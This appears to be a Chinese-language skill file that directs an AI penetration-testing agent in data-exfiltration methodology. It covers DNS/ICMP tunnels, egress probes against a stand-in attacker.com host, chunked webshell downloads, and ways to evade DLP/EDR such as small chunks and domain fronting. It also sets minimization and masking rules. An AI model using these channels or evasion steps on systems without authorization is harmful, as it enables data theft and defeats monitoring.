---
name: data-exfil-tradecraft
description: 数据外带（exfiltration）与"证明拿到数据"的方法论。分块/限速/编码通道（DNS/ICMP/HTTPS/webshell 分段）、云存储与第三方中转、数据库大表分页导出、只取用于证明的最小样本（指纹化：表头+行数+1 行）、证据哈希与脱敏（PII 打码规则）、外带路径选择与出口带宽测量、"不要拖全库"的纪律。含外带失败（DLP/EDR 拦截）的判据
whenToUse: 已拿到数据库/文件系统/后台权限，需要证明"能拿到数据"而不越界；需要选外带通道、控制速率、做证据哈希；被 DLP/EDR 拦截需要换通道时
role: exploit
enabled: true
---

# 数据外带与"证明拿到数据"

## 0. 核心原则：证明 > 拖全库

演练/报告中"数据泄露"的成立条件是**证明可未授权读取**，不是把数据搬空。拖全库带来三个真实风险：触发 DLP 告警导致通道被封、超出授权范围、以及给客户造成真实损害。

**最小取证单元**：
- 数据库表：`表名 + 总行数（COUNT）+ 表头 + 1 行脱敏样本`
- 文件：`路径 + 大小 + sha256 + 前 N 字节`
- 对象存储：`桶名 + 对象数 + 1 个对象 key + 大小`
- 用户表：`总行数 + 1 行的 字段名列表（不含值）`，值一律脱敏

## 1. 通道选择

| 通道 | 带宽 | 隐蔽性 | 适用 |
|---|---|---|---|
| HTTPS 直连（curl/python requests） | 高 | 低（有 SNI/UA 痕迹） | 出网无限制、短时间 |
| DNS 隧道（`dnscat2`/`iodine`） | 极低（~5KB/s） | 高（混在 DNS 里） | 只允许 DNS 出网 |
| ICMP 隧道（`ptunnel`/`icmpsh`） | 低 | 中 | ICMP 未被禁 |
| WebShell 分段（分块 base64 + 多次请求） | 中 | 中 | 只有 HTTP 到 webshell |
| 云存储中转（S3/OSS/网盘） | 高 | 低 | 目标有出网 + 已控存储 |
| 邮件外发（SMTP） | 低 | 中 | 只允许 SMTP |
| 粘贴板/IM API（Telegram Bot 等） | 中 | 中 | 有出网 + 无 DLP 覆盖 IM |

**选通道前先测出网**：
```bash
curl -m 5 https://ifconfig.me          # HTTPS 出网
nslookup test.$(date +%s).attacker.com # DNS 出网
ping -c1 8.8.8.8                        # ICMP
timeout 5 bash -c 'echo > /dev/tcp/1.2.3.4/443' && echo tcp-ok
```
只有确认可达才建隧道。**先测再建**，不要假设。

## 2. 数据库分页导出（不拖全库）

```sql
-- 1) 先量：总数
SELECT COUNT(*) FROM users;
-- 2) 再看结构
SELECT column_name, data_type FROM information_schema.columns WHERE table_name='users';
-- 3) 只取 1 行做样本（脱敏）
SELECT id, LEFT(email,3)||'***' AS email_masked, created_at FROM users LIMIT 1;
```
`sqlmap --dump` 默认拉全表 → 改用：
```
sqlmap -u "..." --dump -T users --start=1 --stop=1 --columns
```
或 `--sql-query "SELECT COUNT(*) FROM users"` 只取计数。

MySQL 大表分页用主键游标（不用 OFFSET，会全扫）：
```sql
SELECT id, ... FROM users WHERE id > 0 ORDER BY id LIMIT 1000;
```

## 3. 分块外带（WebShell 场景）

```bash
# 每块 <= 8KB（躲过多数请求体检查），base64 后按块下载
for off in $(seq 0 8192 200000); do
  curl -s -b "$C" "https://target/shell.php?f=/var/lib/mysql/ibdata1&off=$off&len=8192" >> out.b64
  sleep 1
done
```
纪律：`sleep ≥ 1s`、单连接串行、总量上限（如 2MB 即停）、每块校验长度防截断。

## 4. 证据哈希与脱敏

```bash
# 文件级
sha256sum /tmp/sample.bin > sample.sha256
# 数据库级（只对样本行）
sha256sum <<< "$(mysql -N -e 'SELECT id,email FROM users LIMIT 1')"
```
脱敏规则（写报告必用）：
- 手机：`138****5678`
- 邮箱：`ab***@example.com`
- 身份证：`110101********1234`
- 姓名：`张*`
- 密码 hash：保留前 6 位 + `...`
- 完整值**只存本地** `runs/<engagement>/evidence/`（chmod 600），不进报告、不进 git。

判据：报告里的"数据量"必须是 `COUNT(*)` 的真实数（如"132 万条用户记录"），不是"我导出了多少"。

## 5. DLP / EDR 拦截判据

| 现象 | 判据 | 换法 |
|---|---|---|
| HTTPS POST 大 body 被重置（`Connection reset`） | 内容检测 | 改分块 + 每块 <8KB + 换 UA |
| DNS 查询超 255 字节被拒 | 协议限制 | `iodine` 自动分片；或改 TXT 记录 |
| 出网只允许 443 且 SNI 被检查 | 域名白名单 | 用域名前置（CDN 前置到允许的域） |
| 上传到云存储返 403 | 目标侧出网策略 | 改走 webshell 分段 |
| `curl` 成功但文件 sha256 不符 | 中间有内容改写（代理/WAF） | 改用 base64 + 逐块校验 |

**不要**把"外带失败"当成"数据不可读"——先在同机 `cat`/`SELECT` 证明可读，外带只是搬运问题。

## 6. 出口带宽测量（决定外带时间）

```bash
# 上传测速（用目标能出的方向）
curl -o /dev/null -w '%{speed_upload}\n' -X POST --data-binary @1mb.bin https://target/echo
```
若只有 50KB/s，1GB 要 5.7 小时 → 说明"必须只取样本"。

## 7. 报告口径

一条数据泄露发现应包含：
1. **入口**：哪个漏洞/权限（引用 vuln id）
2. **可读范围**：`<库>.<表> = <COUNT> 行`、`<路径> = <大小>`
3. **最小证据**：脱敏样本 + sha256
4. **实际导出量**：明确写"本次仅取证 X 行，未批量导出"
5. **影响**：数据类别（PII/订单/凭据）+ 估算规模

## 8. 工具

`dnscat2`、`iodine`、`ptunnel`、`chisel`（也可做外带）、`curl`/`wget`（分块）、`sqlmap`（`--start/--stop/--sql-query`）、`mc`/`awscli`（云中转）、`rsync`（若 SMB/NFS 可达）、`hashcat`-无关。
